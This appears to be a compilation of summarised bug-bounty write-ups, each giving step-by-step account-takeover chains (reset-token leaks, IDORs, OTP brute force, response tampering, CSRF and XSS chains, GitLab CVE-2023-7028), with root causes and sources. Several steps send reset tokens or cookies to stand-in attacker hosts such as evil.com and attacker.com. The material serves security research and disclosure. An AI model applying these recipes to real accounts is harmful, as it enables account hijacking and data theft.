**Target:** Email/advertising platform with SSO accounts (bounty program, redacted)

**Severity/Bounty:** Critical (account takeover)

1. Read the JS bundles and enumerate every endpoint by hand (about 200 of them) - look for one that takes an email address and returns an id.
2. Such an endpoint exists: it resolves a user's unique id for any email, does not check whether the address is an SSO account, and also returns the user's saved location (PII) and internal IPs. It was reported as informative, so keep the ATO chain for it.
3. Confirm the value is a user id by feeding it to endpoints keyed by `user_id`.
4. Find `emailPreview`: a leftover test endpoint that renders and sends a chosen account email to any address you pass (usable for mail bombing, or to unsubscribe other users).
5. The takeover: trigger "forgot password" for the victim's email so the reset message is generated, then call `emailPreview` with the victim's `user_id` - the reset mail, with its token, arrives in your own mailbox.
6. Use the token from that mail on the reset form to set the victim's password, then log in and verify (owner-side proof).
7. Report the whole chain as one issue: id disclosure, email preview to an attacker address, and the reset token.
Root cause: A test/preview endpoint mailed account messages to an attacker-chosen address, and the application trusted a user id resolved from an unauthenticated lookup, so the password-reset message and its token could be redirected to the attacker.

> Source: https://medium.com/@omarahmed_13016/%D9%90account-takeover-hidden-in-javascript-files-plus-some-extra-work-my-type-a2eb8208f049

---

## Chaining a password-change IDOR, a missing rate limit and a second IDOR gave 0-click mass account takeover

**Target:** E-commerce platform (bug bounty)

**Severity/Bounty:** Critical (mass account takeover)

1. While mapping `GET /api/v2/customers/change-password/<6-digit id>` note that the id is sequential and that the endpoint demands the old and the new password - on its own the impact looks like nil.
2. Note that the same endpoint applies no rate limiting: unlimited attempts are accepted without a ban or a block.
3. Find a second endpoint, `GET /api/orderbox/v2/reseller/customers/<6-digit id>`, that returns the customer's data for the same id space, including the email address.
4. Chain it: take the victim's email from the second endpoint, change their password through the first one (same id), and supply the unknown old password by brute force - the missing rate limit is exactly what makes that feasible.
5. Result: with no interaction from the victim you can take over any account whose id you can guess, and the id space is small enough to enumerate.
6. Report the chain rather than the parts: write the "useless" findings down, because they are the raw material of the escalation.
Root cause: Neither endpoint verified that the caller owned the customer id, and the password-change endpoint applied no attempt throttling, so an id-swap plus brute force turned into account takeover.

> Source: https://medium.com/@haitamelkhorazmi/chaining-low-impact-bugs-leads-to-0-click-mass-ato-4e7016d22121

---

## The activation link's callback parameter was reused by the password reset, giving zero-click account takeover plus an IDOR over every user

**Target:** Online coding-class platform (bug bounty)

**Severity/Bounty:** Critical (0-click account takeover + mass user data)

1. During recon find the activation link format: it carries a `callback=<domain>` parameter that redirects after activation - replacing it with `evil.com` proves an open redirect.
2. The same `callback` parameter appears in the password-reset activation link, and it is not filtered there either.
3. To weaponise it, host a page that reads the token from the query string (`ato.php?token=`) and immediately calls the set-password request with it - the victim only has to click the link, and the password is changed with no interaction.
4. With a Collaborator-style listener you can capture the token manually instead, but the click-through variant needs no manual step at all.
5. Chain the IDOR: `https://apps.target.tld/api/entry/detail/secondapp/{id}` returns the user record for any id, so enumerate it and pull the whole user base (emails included).
6. Report the reset-flow callback as an account-takeover primitive (not merely an open redirect) and the entry-detail endpoint as an IDOR.
Root cause: The reset flow reused the unvalidated activation callback parameter and accepted a token handed to it by an attacker page, and the entry-detail API returned any user's record by id.

> Source: https://kresec.medium.com/one-click-account-takeover-idor-leaks-all-user-information-863bd951c5e

---

## The password-reset OTP check trusted the PAN and user id in the request, so both could be swapped

**Target:** PAN-based financial service (bug bounty)

**Severity/Bounty:** Critical (account takeover)

1. The password reset is identity-based: the user enters their PAN, the service generates an OTP, and after the code is confirmed the user may set a new password.
2. Intercept the OTP confirmation request: it carries two parameters, `PAN` and `userID`, and both contain the PAN that was typed into the form.
3. Replace them with the PAN and the user id of another customer. The server does not notice that the code was issued for a different identity - it only checks that a valid code was presented.
4. The reset completes and the password is changed for the other account.
5. Log in with the new password: full takeover of a victim account, without any interaction from them.
6. Report with the two requests side by side. The verification must bind the code to the identity it was issued for (the code has to be looked up together with the PAN), and the PAN in the request must match the account being reset.
Root cause: The OTP verification checked the code but not the identity it belonged to, so the PAN and user id in the request could be replaced and another customer's password reset.

> Source: https://sumedhgharpande.medium.com/how-i-discovered-a-sneaky-account-takeover-vulnerability-530c3a080a20

---

## 0-click account takeover via change-email: user-ID enumeration + 6-digit code brute force

**Target:** app.example.com (client engagement)

**Severity/Bounty:** ->

1. Change Email takes _method=PUT&_csrfToken=...&id=<5-digit>&current_email=...&new_email=...&email_again=... - the _csrfToken is not bound to the session or account.
2. Brute-force id from 00000 to 99999 in Intruder (attacker's own current_email/new_email): the rendered responses leak each user's email - a full ID-to-email dump.
3. Submit the change-email request for the victim's id with new_email=attacker@... - the server emails a 6-digit confirmation code to the victim.
4. Brute-force the 6-digit confirmation code (no rate limit on validation) - the email changes to the attacker's, then password reset completes the takeover.

Root cause: Change-email authorizes by client-supplied user ID with an unbound CSRF token, and the confirmation code has no attempt limit.

> Source: https://medium.com/@hmuhamm3d/unleashing-chaos-the-tale-of-the-0-click-account-takeover-21c2cedabc4b

---

## One-click account takeover - open redirect in authorize flow leaks the Auth-Token in the URL

**Target:** example.com (loginCloud portal)

**Severity/Bounty:** ->

1. The login flow uses https://example.com/authorize?client_type=loginCloud&view_type=web&redirect_uri=https:%2F%2Fexample.com%2Fsystems&client_id=cloud_portal&response_type=code&grant_type=password
2. Change redirect_uri to https:%2F%2Fattacker.com - after login you are redirected to attacker.com (open redirect).
3. Notice the site discloses the Auth-Token in the URL after login.
4. Inject a Burp collaborator link as the redirect_uri and wait - the server transmits the token to the collaborator.
5. https://example.com/systems?code=Auth-Token does nothing, but https://example.com/account?code=Auth-Token works - the code is consumed on the /account path and logs into the victim's account.
6. Full chain: victim clicks the crafted authorize URL with the attacker redirect_uri, logs in, and their Auth-Token lands on the attacker's server for immediate account access.

Root cause: The OAuth-style authorize endpoint does not validate redirect_uri, and the post-login Auth-Token is passed in the URL where the open redirect exfiltrates it.

> Source: https://medium.com/@hmuhamm3d/unveiling-the-one-click-account-takeover-it-started-with-an-innocent-open-redirect-9f4942ddf03f

---

## Password-reset response leaks the reset token + password hash + PII for any account (2500 EUR)

**Target:** redacted.com (public bug bounty program)

**Severity/Bounty:** P1, 2500 EUR

1. PUT /api/v1/people/forgot_password with body {"email":"victim@gmail.com"} - the RESPONSE contains activation_code, reset_password_code, the user id, first/last name, email and the crypted_password hash.
2. Verify the leaked reset_password_code matches the token in the reset link emailed to the account owner - it does (also reproducible from a private-browsing session, so it is not a session artifact).
3. Craft the reset URL: https://www.redacted.com/reset_password?code=<leaked reset_password_code>&id=<leaked id>
4. Open the link and set a new password for the victim - full account takeover with zero victim interaction.
5. Also found on the same app: login brute-force (no captcha/rate limit, P4) enabling password spraying.

Root cause: The forgot_password API returns the reset token, activation code and password hash in the HTTP response for arbitrary emails - the token is valid and immediately usable.

> Source: https://infosecwriteups.com/account-take-over-through-reset-password-token-leaked-in-response-2500-reward-b643f97a7c67

---

## Account takeover via split Email/Username parameters in the reset-password API

**Target:** apisub.target.com / sub.target.com

**Severity/Bounty:** ->

1. Navigate as a normal user and find the password-reset endpoint: POST /api/Membership/ResetPassword with body Email=...&Username=...&Url=...&UrlSiteCollection=...&Language=...&SiteName=...&ConnectionString=...
2. The app uses the email AS the username after account creation, but the API accepts Email and Username as separate parameters.
3. Change the Email parameter to an attacker-controlled address while keeping Username=<victim's email/username>.
4. The response is "OK;LinkSent" - the password reset link for the VICTIM's account is delivered to the ATTACKER's mailbox.
5. Open the link and set a new password - account takeover.

Root cause: The reset API resolves the account by the Username parameter but mails the reset link to the separately-supplied Email parameter, allowing the delivery address to be swapped.

> Source: https://rewscel.medium.com/account-takeover-through-password-reset-functionality-af07636db302

---

## ATO chain - non-expiring guessable reset token + IP-based rate limit bypassed with IP Rotate

**Target:** TARGET.COM (bug bounty)

**Severity/Bounty:** ->

1. Password reset emails a link of the form TARGET.COM/redirect?action=reset_password&lang=EN&code=CODEHERE - the whole reset hinges on the single CODE value, which is guessable but slow to brute-force.
2. Leave the emailed link unused for a day, then use it - the token still works: no expiry.
3. Try brute-forcing CODE - a rate limit blocks the attempts, but the block is per-IP only.
4. Bypass the IP-based limit with the Burp extension "IP Rotate" (routes each request through different AWS IPs).
5. With no expiry and effectively no rate limit, brute-force the victim's CODE and reset their password - account takeover.

Root cause: Reset tokens never expire and are the only secret in the reset URL, while the brute-force protection is IP-based and trivially rotated.

> Source: https://medium.com/@ozomarzu/chain-of-rate-limit-bypass-and-weak-token-expiry-leads-to-account-take-over-d9cddf598c9c

---

## One-click ATO - change-email confirmation link operates on the clicker's session instead of the requester's

**Target:** redacted.com (online administration SaaS for small businesses)

**Severity/Bounty:** ->

1. The profile > Change email feature sends a confirmation link when a new email is requested; testing IDOR by modifying CurrentUserBE.Email changed the victim's email once, then stopped working - the parameter is NOT the flaw.
2. Realize the confirmation link is not bound to the requester: when clicked, the email change applies to the user of the CURRENT session.
3. Attack: the attacker requests an email change to the ATTACKER's own email and receives the confirmation link.
4. Trick the victim (while logged in) into clicking the attacker's confirmation link - the VICTIM's account email is changed to the attacker's address.
5. Run forgot-password on the victim's account - the reset mail now goes to the attacker - full account takeover.

Root cause: The email-change confirmation token is redeemed against the session that presents it rather than the account that requested the change, so any logged-in victim can be swapped onto the attacker's email.

> Source: https://dynnyd20.medium.com/one-click-account-take-over-e500929656ea

---

## Forgot-password IDOR - recovery_process accepts the victim's userid with the attacker's own recovery id

**Target:** www.wardahbeauty.com

**Severity/Bounty:** ->

1. Create attacker (userid 111111) and victim (userid 222222) accounts.
2. As the attacker, run the normal forgot-password flow: request the reset link (with reCAPTCHA), receive the email, and reset your own password once.
3. Inspect the reset request in the browser network tab: POST /auth/recovery_process with body id="99999" (the recovery id mapped to the token) + userid="111111" + password fields.
4. Replay the same request changing only userid to the victim's (222222) - response: {code:200, 'Your password has been reset'} - the victim's password is now the attacker's chosen password.
5. Login as the victim: full account takeover of any user whose numeric userid is known/enum.

Root cause: The password-recovery endpoint validates the recovery token/id but resolves the target account from the client-supplied userid parameter, so a valid self-service token can reset any user's password.

> Source: https://medium.com/@blackarazi/broken-access-control-idor-on-forgot-password-could-lead-to-attacker-change-password-for-every-e1b18e075b5a

---

## OTP brute-force chained with response manipulation - zero-click account takeover (P2)

**Target:** redacted.com (forgot-password flow, AWS API Gateway/CloudFront)

**Severity/Bounty:** P2

1. Start forgot-password with your own account; enter a wrong code and capture the verify request: POST /api/redacteduser/forgot-password/verify-code with JSON {email, code, emailVerificationId} (CSRF token + session cookie present but irrelevant).
2. Send to Intruder (no rate limit): brute-force the 6-digit code; 99 wrong responses have length 989, the valid one 988 with {"success":true}.
3. Response manipulation leg: in Burp Proxy, right-click the request with the INVALID code -> Do intercept -> Response to this request; forward and edit the JSON {"success":false} to {"success":true}.
4. The frontend accepts the tampered success flag and renders the new-password page; set a new password - the backend honors it.
5. Chain result: brute-force (or even a single tampered response) -> new password -> account takeover with zero victim interaction; accepted as P2.

Root cause: The verify-code endpoint lacks rate limiting (OTP brute-force) AND the password-change gate is enforced only by the client-side interpretation of the success flag, so tampering the response bypasses server verification entirely.

> Source: https://medium.com/@cyberpro151/otp-bruteforce-chained-with-response-manipulation-leads-to-zero-click-account-takeover-7d1bee79a19f

---

## Three criticals in one site - XSS in userid, OTP response replay, and forgot-password by user ID

**Target:** undisclosed site

**Severity/Bounty:** -> (three chained findings)

1. Reflected XSS in profile_details.php?userid= - simple payloads error at first; after parameter/payload iteration the payload executes (account takeover vector via link).
2. OTP response replay: in forgot-password, submit a WRONG OTP and intercept the response ('Invalid pin'); replace the response body with the parameters of a PREVIOUS successful OTP response - the flow accepts it and proceeds.
3. Note the limitation: OTP bypass alone needs the victim's phone number to be useful.
4. Forgot-password by user ID: capture all requests from account creation onward; the password-reset flow accepts just the USER ID parameter - change any user's password knowing only their user ID.
5. Chain: the user-ID password reset is the direct no-interaction ATO; the OTP replay provides the same on phone-based flows.
6. Technique: (1) intercept RESPONSES of failed verification steps and replay earlier successful response bodies over them; (2) enumerate the minimal parameter set a reset flow actually requires - often just an internal ID.

Root cause: Password reset authorizes on a guessable user ID without ownership verification, and the OTP gate is enforced only by the client's reading of the response body, which can be replaced with a prior successful response.

> Source: https://medium.com/@ckachhadiya007/how-i-found-three-critical-vulnerability-in-one-site-70fc513669d8

---

## GitLab CVE-2023-7028 in the wild - version fingerprinting via revision ID, then dual-email reset takeover

**Target:** target's self-hosted GitLab (16.2.1)

**Severity/Bounty:** -> (real-target CVE exploitation)

1. Reach the GitLab login page - note the 'Register now' link (open registration; even if the account awaits admin approval, registration being open tells you the instance is reachable).
2. Fingerprint the version WITHOUT logging in: view the page source and locate the revision ID; search that hash in the GitLab FOSS repository - it maps to the exact version (here 16.2.1).
3. Match against CVE-2023-7028's affected ranges (16.1-16.1.5, 16.2-16.2.8, 16.3-16.3.6, 16.4-16.4.4, 16.5-16.5.5, 16.6-16.6.3, 16.7-16.7.1) - 16.2.1 is vulnerable.
4. The flaw (password_controller_spec.rb): the reset endpoint accepts an ARRAY of email addresses without validating that only one is present - the reset email with the token goes to ALL addresses in the list.
5. Craft POST /users/password with the CSRF authenticity_token and the email[] parameter containing BOTH a valid victim GitLab user (user@target.com) AND the attacker's address.
6. The reset-token email lands in the attacker's mailbox too - click it and set a new password: account takeover of the GitLab user.
7. Technique: for any self-hosted GitLab, fingerprint via page-source revision ID -> GitLab FOSS mapping before CVE matching; then test the dual-email reset array directly.

Root cause: The vulnerable GitLab version's password-reset controller accepts multiple email addresses per request and mails the reset token to all of them, allowing an attacker to receive a victim's reset token.

> Source: https://medium.com/@red.whisperer/real-world-gitlab-account-take-over-b2e9896a1835

---

## Harvesting an unused CSRF token - drop the consuming request, then fire the forged one with guessed user_ids

**Target:** undisclosed web application (update-email function)

**Severity/Bounty:** -> (full ATO chain)

1. Target the update-email function: it is CSRF-protected with a per-request csrf_token, and the user_id parameter enforces IDOR protection.
2. Exhaust the standard CSRF bypasses first (all fail): removing the parameter, empty value, csrf=0, csrf[]=0 array, Content-Type change, POST->GET conversion; also parameter pollution user_id=<attacker>&user_id=<victim> and separator characters (%00, %09, %20, %0a, %1c).
3. KEY BYPASS - harvest a FRESH, UNCONSUMED token: perform an update-email request in Burp, capture the new csrf_token value, then DROP the request (never let the server consume it) - unused tokens stay valid.
4. Build the CSRF PoC page embedding the harvested token; it validates because the server only checks token validity, not single use.
5. For the user_id: IDs are sequential and guessable - embed a guessing loop in the same script (a stored XSS could fetch it, but guessing avoids user interaction).
6. Result: change ANY user's email to an attacker-controlled address, then hit the password-reset page with that address - complete account takeover.

Root cause: CSRF tokens are not consumed on use-failure paths (a captured-but-dropped request leaves the token valid), and the email-update endpoint authorizes on a guessable user_id, together enabling a forged cross-site email change and password reset.

> Source: https://medium.com/@ozomarzu/csrf-bypass-combined-with-idor-to-complete-account-takeover-f4995c5946d3

---

## Duplicate-username swap in the profile update - log in as the victim with your own password

**Target:** leading automobile brand (undisclosed)

**Severity/Bounty:** -> (account access without victim password)

1. Notice that the backend processes some profile fields (username, email) unencrypted while the rest of the traffic is protected.
2. In User1's profile-update request, change the username to match User2's username - the server returns 200 OK (no uniqueness check on the update).
3. Log out and log in as User2 using the modified credentials (User2's username with User1's password) - the system accepts them and grants User2's account.
4. Root pattern: the update endpoint accepts duplicate usernames and the login matches on username, so overwriting another user's name with yours transfers their login identity to your known password.
5. Technique: wherever a profile update lets you set a username/email, try DUPLICATING another user's value - if accepted, immediately test whether login now resolves that identity to your credentials.

Root cause: The profile-update endpoint lacks a uniqueness constraint on username and the authentication flow resolves accounts by username, allowing one user to claim another's login identity.

> Source: https://medium.com/@anekantsinghai/unveiling-an-account-takeover-vulnerability-in-a-leading-automobile-brand-aa41a4e94bfb

---

## Login-page XSS into the batch admin API - JS-hardcoded CSRF token and OldPassword:null

**Target:** account.secret.com (undisclosed SaaS)

**Severity/Bounty:** -> (full ATO chain; sad ending = low reward)

1. Find the reflection: parameter-pollute the redirect - https://account.secret.com?RedirectUrl=/app/workspaces?RedirectUrl=<payload> - the second RedirectUrl escapes into the page.
2. The XSS only fires while LOGGED OUT (add &UserLoggedOut=true or /login/); logged-in sessions default RedirectUrl to /app/workspaces and swallow the payload.
3. Session cookie is HTTPOnly and invalidated on logout, so direct cookie theft is worthless (initially a P3 reflected XSS).
4. Read the page JavaScript: the app HARDCODES the user's CSRF token (const CsrfToken = '1_v7chmmhxvdd3cy0';) - any XSS context or token-leak vector exposes it.
5. Study the internal API: POST /internal_api/app.php?BatchRequest=true&UserId=<id> takes ExpectedUserId + Token + Calls[] - a batch function-call protocol.
6. Forge the batch: Calls[0][Function]=UpdateUser with Parameters {UserId: victim, Email: attacker, IsAdmin: true, IsOwner: true, NewPassword: 'Attacker@1234', OldPassword: null} - OldPassword is NOT required, and admin/owner flags are client-settable.
7. Send the forged batch with the leaked CSRF token: the victim's password and email are changed to the attacker's, with admin privileges - full account takeover.
8. Technique: (1) HTTPOnly cookies do not kill an XSS when the CSRF token lives in JS; (2) audit batch/RPC-style APIs (Calls[Function]+Parameters) for functions that accept password changes with OldPassword:null and role flags.

Root cause: The batch admin API trusts a JS-exposed CSRF token, accepts OldPassword:null on UpdateUser, and permits client-set IsAdmin/IsOwner flags, so any script execution on the origin converts directly into account takeover.

> Source: https://imwaiting18.medium.com/account-takeover-with-a-sad-ending-31ab82f09a5b

---

## Reflected XSS to ATO on WordPress - fetch the nonce from the DOM, change the email, reset the password

**Target:** WordPress application (undisclosed, pentest)

**Severity/Bounty:** -> (full ATO chain)

1. Goal: force the victim's account email to change to the attacker's address, then use the standard forgot-password flow. Direct cookie theft fails (WordPress session cookies HTTPOnly).
2. Find the entry: reflected XSS at /login/confirmmail.php?email=<img/src/onerror=print()>.
3. Obstacle: the change-email form is nonce-protected (WordPress save-account-details-nonce).
4. Exploit script: fetch the account-edit page HTML with the victim's session, parse it with DOMParser, extract doc.getElementById('save-account-details-nonce').value.
5. POST the email-change form with the harvested nonce and the attacker's email - the victim's account email changes.
6. Trigger forgot-password for the new email, receive the reset mail, set the password: account takeover.
7. Technique: nonce-protected forms are not XSS-proof - the running script shares the victim's session, so fetch-then-parse the form page for its nonce before submitting; pair the email change with the password-reset flow for the takeover.

Root cause: The reflected XSS executes in the victim's authenticated origin, and the email-change form's nonce is retrievable from the DOM, allowing the account email to be swapped and the password reset via the standard flow.

> Source: https://medium.com/@majix_de/reflected-xss-to-account-takeover-0fc429be34e8

---

## Cognito chain - checkExistUser leaks the username hash, setPasswordCognitoAdmin takes it

**Target:** redacted.com (undisclosed, AWS Cognito backend)

**Severity/Bounty:** -> (zero-click ATO)

1. Find the backend endpoint checkExistUser - it takes a user-email to verify existence (user enumeration).
2. Observe the RESPONSE: it returns the user's Username hash value, not just a boolean.
3. Locate the password-reset flow's backend request: setPasswordCognitoAdmin, which performs the password change.
4. The setPasswordCognitoAdmin request expects a Username hash and a new password value - no proof of reset-token possession.
5. Feed the victim's Username hash (from checkExistUser) plus an attacker-chosen password - 200 OK.
6. Log in as the victim with the new password: complete zero-click account takeover (user enumeration chained into an admin password-set).
7. Technique: on Cognito-backed apps, enumerate the backend the frontend drives - existence-check endpoints often return the internal username/hash, and admin password-set endpoints accept it without the reset token.

Root cause: The password-set endpoint authorizes on the username hash alone (obtainable from the unauthenticated existence-check endpoint) instead of validating the reset token, enabling zero-click takeover.

> Source: https://medium.com/@shravanisheshasai/a-story-of-zero-click-complete-account-takeover-650784c2d229

---

## One CallbackUrl, two takeovers - the same parameter poisons password reset and OpenID

**Target:** app.example.com + api.example.net (private HackerOne program)

**Severity/Bounty:** high x2 (four-digit total bounty)

1. Bug 1 - reset flow: the password-reset request is JSON {"Email": victim@example.com, "CallbackUrl": "https://evil.com/auth/reset-password"} - the CallbackUrl parameter is client-controlled.
2. The reset link mailed to the victim is built on the attacker's callback: attacker.domain.com/auth/reset-password?token=<token> - when the victim clicks, the token lands on the attacker's server (one-click ATO).
3. Reported as high; rewarded.
4. Bug 2 - same parameter elsewhere: search the application JavaScript for the parameter name - CallbackUrl also appears in the OAuth/OpenID flow.
5. The identity-provider entrypoints accept it too: https://api.example.net/openid/google?callbackUrl=https://attacker.com/auth/register - the authentication response (code/token) redirects to the attacker's domain (one-click ATO via intercepted OpenID response).
6. Technique: when a dangerous parameter surfaces in one flow, grep the JS bundle and replay it in EVERY flow that uses the same name - parameter names are reused across reset, OAuth/OpenID, invites, and webhooks, and the validation rarely travels with the name.

Root cause: The CallbackUrl parameter is trusted in both the password-reset and OpenID flows, letting an attacker position their domain as the destination for reset tokens and authentication responses.

> Source: https://cametom006.medium.com/how-a-single-parameter-led-to-two-ato-cases-c3cf2f4d00c2

---

## Authorization: null on the reset API - and feed it the hash of your own password

**Target:** hamm.com (food brand website)

**Severity/Bounty:** -> (zero-click ATO)

1. Map the password-reset API: a PUT request, Authorization header, and password values that appear as 64-character hashes (SHA-256).
2. Try method tampering (PUT variations) - nothing; then manipulate the Authorization header: REMOVE its value (set to null) - the request still returns 200 OK.
3. Changing the victim's password to a plaintext value fails (the field expects the hash) - so mirror the format: take the password the reset functionality would assign and hash your own chosen password the same way.
4. Compute Hash(Attack3rX@P4ssw0rd) with SHA-256 and submit it as the victim's new password value (with the nulled Authorization header) - accepted.
5. Log in as the victim with Attack3rX@P4ssw0rd - zero-click account takeover.
6. Technique: (1) an Authorization header emptied to null sometimes passes the middleware's existence check; (2) when a password field rejects plaintext, inspect how the legit flow transmits passwords (hashed) and submit the HASH of your chosen password - the backend stores what you send and compares on the same transform.

Root cause: The password-reset API validates only the presence of the Authorization header (null passes) and accepts a pre-hashed password value, allowing an unauthenticated caller to set any account's password.

> Source: https://medium.com/@karimelsayed0x1/your-account-is-now-mine-fd80ad56f868

---

## Reset tokens survive an email change - the old inbox keeps a live key to the account

**Target:** undisclosed program (marked duplicate by triage)

**Severity/Bounty:** -> (reset-token lifecycle flaw)

1. Request a password reset for the account: the reset link is mailed to the old address (free@Palestine.com) - leave it unused; the token does not expire.
2. From the account's control panel, CHANGE the account email to a new address (free@Palestine.gov).
3. Return to the first mailbox and click the OLD reset link: it is still VALID after the email change - the flow still resets the password of the account that now belongs to the new address.
4. Impact: a user who suspects compromise and rotates their email address does NOT invalidate reset links already sent to the old inbox - an attacker holding the old mailbox (recycled corporate addresses, expired domains, provider reassignment) retains a working path back into the account.
5. Report: reset tokens must be invalidated on email change (program marked it duplicate - the class is real).
6. Technique: pair every email-change test with a PRE-EXISTING reset link - request reset BEFORE the email change, then change, then click; token-lifecycle checks (expire-on-change, expire-on-use, expire-on-time) are three separate tests on the same flow.

Root cause: Password-reset tokens are not invalidated when the account's email address changes, leaving live reset links deliverable to the old (potentially attacker-controlled) mailbox.

> Source: https://medium.com/@saeidmicro/logic-bug-forget-password-link-not-expiring-after-email-change-4edc6f2dce22

---

## Accounts-center auth_proof magic link - the login that survives password changes ($3,000)

**Target:** accountscenter.facebook.com (Facebook/Meta bug bounty)

**Severity/Bounty:** $3,000 (Meta)

1. Set up a Facebook account center with MULTIPLE connected accounts (Facebook + Instagram) at accountscenter.facebook.com.
2. Explore the accounts-center endpoints with the connected-account state: one endpoint (redacted in the write-up) returns an auth_proof_json structure - the material the SSO flow uses to build Facebook login MAGIC LINKS.
3. Extract the token from auth_proof_json and construct the magic-link login URL for the connected Facebook account.
4. Test persistence condition 1: log out of the Instagram session AND change the Instagram password - the magic link STILL logs into the connected Facebook account.
5. Test persistence condition 2: disable 'Logging in with accounts' (the cross-account login setting between Instagram and Facebook) - the magic link still works.
6. Test longevity: the link remains usable WEEKS later - a permanent, passwordless entry into the account.
7. Report to Meta: per their own triage, the two conditions - link survives password change, and works with cross-account login disabled - are precisely the security bug. Bounty: $3,000.
8. Technique: (1) multi-account 'accounts center' surfaces are a distinct SSO tier - the cross-account auth material (auth_proof/magic links) is validated by different rules than normal login; (2) the discriminating tests for any magic-link/login-link token are ALWAYS: does it survive a password change, does it survive logout, does it survive disabling the feature that minted it, does it expire at all; (3) report framing that quotes the vendor's own security requirements (what the link must NOT survive) makes the triage argument for you.

Root cause: The accounts-center SSO issued auth_proof tokens and login magic links that were not invalidated on password change, session logout, or disabling of cross-account login, leaving a permanent passwordless entry path into connected accounts.

> Source: https://medium.com/@patrick-mns/desvendando-uma-vulnerabilidade-no-single-sign-on-do-facebook-minha-jornada-e-recompensa-de-3-000-9c1bcd2a9f4d

---

## Token-less password update + invite-leaked UUID + lockout-forced reset (ATO chain)

**Target:** private Bugcrowd program (AI team-collaboration platform; redacted as vulnerable.com)

**Severity/Bounty:** ATO (rewarded; triaged Apr 9, rewarded Apr 19 2024)

1. Bug 1 - the token-less password update: the password change is a POST /auth/update-password with body {user: <UUIDv4>, password, token}. DELETE the token parameter from the body entirely and send: response 409 WITH the user's data - and the password is changed anyway (old password stops working). The token is only validated when present.
2. Remaining problem: you need the victim's UUIDv4. The `user` id is visible on login for your own account, but not for others. Replacing `user` with `email` errors out; Wayback-style URL archaeology found nothing.
3. Bug 2 - the invite UUID leak: invite the victim's already-registered email into YOUR workspace (attacker workspace): the invitation response returns a UUIDv4 for the victim - but it is a DIFFERENT, per-workspace UUID, and update-password rejects it.
4. The linking trigger: perform a forgot-password reset on the victim account (test with your own victim account first) - after a reset, the platform's login dashboard shows BOTH workspaces (original + the attacker's invitation, even unaccepted), and the invitation UUID becomes ACCEPTED by update-password: the reset links both UUIDs to the same email/account.
5. Bug 3 - forcing the victim to reset: the platform locks an account after SIX failed login attempts, and the only recovery is a password reset - which is exactly the action the attacker needs the victim to perform.
6. Full chain: (1) attacker creates a workspace and invites the victim's email (acceptance NOT required); (2) attacker fails 6 logins on the victim's account to lock it; (3) the locked victim performs forgot-password and resets - this links the attacker-invitation UUID to the victim's account; (4) attacker reads the victim's UUID from his own workspace; (5) attacker POSTs /auth/update-password with that UUID, a new password, and the token parameter DELETED - password changes; (6) attacker logs in as the victim; the victim has lost access.
7. Persistence: after the initial takeover, whenever the victim recovers via forgot-password, the attacker can re-change the password at will using ONLY step 5 - no re-invite, no re-lock needed.
8. Technique: (1) parameter-DELETION tests on security parameters (token, code, otp) - many validators only run when the field is present; a 409-with-side-effect response is a strong signal the check and the action are decoupled; (2) invite flows mint workspace-scoped identifiers for arbitrary emails - those identifiers can become globally usable after account-merge events (password reset is the classic merge trigger); (3) the victim-action you need (here: a reset) can often be FORCED via lockout policies - count the lockout threshold and make the policy work for you; (4) chain thinking: none of the three bugs alone was reportable (unaccepted-invite UUID, lockout policy, token-optional endpoint) - the ATO is in the composition.

Root cause: The password-update endpoint validated the security token only when present, invitation flows leaked per-workspace user UUIDs that became account-linked after password resets, and the account-lockout policy let an attacker force the victim into the reset that completed the chain - together enabling full account takeover.

> Source: https://medium.com/@hbenja47/chaining-bugs-for-account-takeover-0b90a2d952af

---

## Self-XSS weaponized by login CSRF - forcing the victim into the attacker's account to fire the payload

**Target:** e-commerce platform, private program (redacted as platform.com)

**Severity/Bounty:** full ATO of any Google-OAuth user (1-click)

1. The platform's user profile has only name, phone and address fields; the Akamai WAF blocks XSS payloads submitted through the frontend.
2. Backend bypass: the profile update is a PUT to accounts.platform.com/v1/account/{UserID} (the platform.com cookies double as Authorization) - the direct API call gets NO WAF inspection, and raw HTML like <u>test or <script> passes.
3. The first-name value is reflected into the homepage inside a script tag as platform.FirstName = <value>; direct quote-breakout fails, but closing the whole tag works: </script><script>alert(document.domain)</script> - a stored self-XSS on the homepage (fires only in the attacker's own session).
4. Weaponize with login CSRF: an auto-submitting form POSTs to www.platform.com/loginto?submit=true with iwPreActions=submit, next=<url-encoded homepage>, and the ATTACKER account EmailAddress/Password - the victim's browser is now logged into the attacker account, and the homepage with the stored XSS renders in the victim's browser.
5. The XSS payload persists the session swap via iframes: iframe1 loads /logout (drops the attacker session - note the 302 quirk requiring an iframe refresh), iframe2 loads /app/oauth/google/signin - Google SSO auto-login; the victim browser still holds the VICTIM's Google session, so it silently logs into the victim account.
6. After a refresh, iframe3 loads /app/OAuth - an endpoint that returns the HttpOnly session cookies as readable JSON in the response body; the payload fetches that JSON and exfiltrates it to the attacker domain.
7. Net result: one crafted link = full account takeover of any user who logs in with Google OAuth.
8. Technique: (1) self-XSS is only dead until you find a session-forcing primitive - login CSRF (an auto-submitting login form on your page) executes your stored payload in the VICTIM's browser while it is authenticated as YOU; (2) WAFs inspect frontend traffic, not the backend APIs the frontend calls - replay profile/settings updates directly against the API host with the site cookies; (3) reflection into a JS string inside a script tag: when quote-escaping blocks the breakout, close the entire </script> tag and open a new one; (4) SSO signin endpoints auto-authenticate with whatever IdP session the browser holds - after a logout, the victim's own Google session re-logs them into THEIR account, completing the swap; (5) hunt for OAuth/session endpoints that echo HttpOnly cookies in the body (JSON session mirrors) - they upgrade XSS to full token theft; (6) the chain order is login-CSRF (fire payload) -> logout -> SSO re-login (victim session) -> cookie-mirror exfil.

Root cause: The platform's login endpoint accepted credential submissions from arbitrary origins (login CSRF), the profile API trusted client-supplied HTML without WAF inspection or output encoding (stored self-XSS), and the SSO flow auto-authenticated whatever Google session the browser held, allowing the three primitives to chain into one-click takeover of any OAuth user.

> Source: https://medium.com/@l_s_/self-xss-login-csrf-oauth-account-takeover-6357f3395b49

---

## The OTP-verify response carries the customer ID the app then trusts

**Target:** site.com (redacted; mobile-OTP login)

**Severity/Bounty:** full ATO demonstrated (card details, address, email, mobile, orders); company never responded to the report

1. Login requires a mobile-number OTP; capture the OTP verification request in Burp.
2. Inspect the OTP-verify RESPONSE: it returns the attacker's own customer ID - the account identifier the client will use for all subsequent authenticated requests.
3. Tamper the response in Burp: replace the customer ID with the victim's (any valid customer ID).
4. Let the app continue: the client now issues its post-login requests with the VICTIM's customer ID - and the server serves the victim account: card details, address, email, mobile number, order history.
5. Full account takeover of any account whose customer ID is known or guessable.
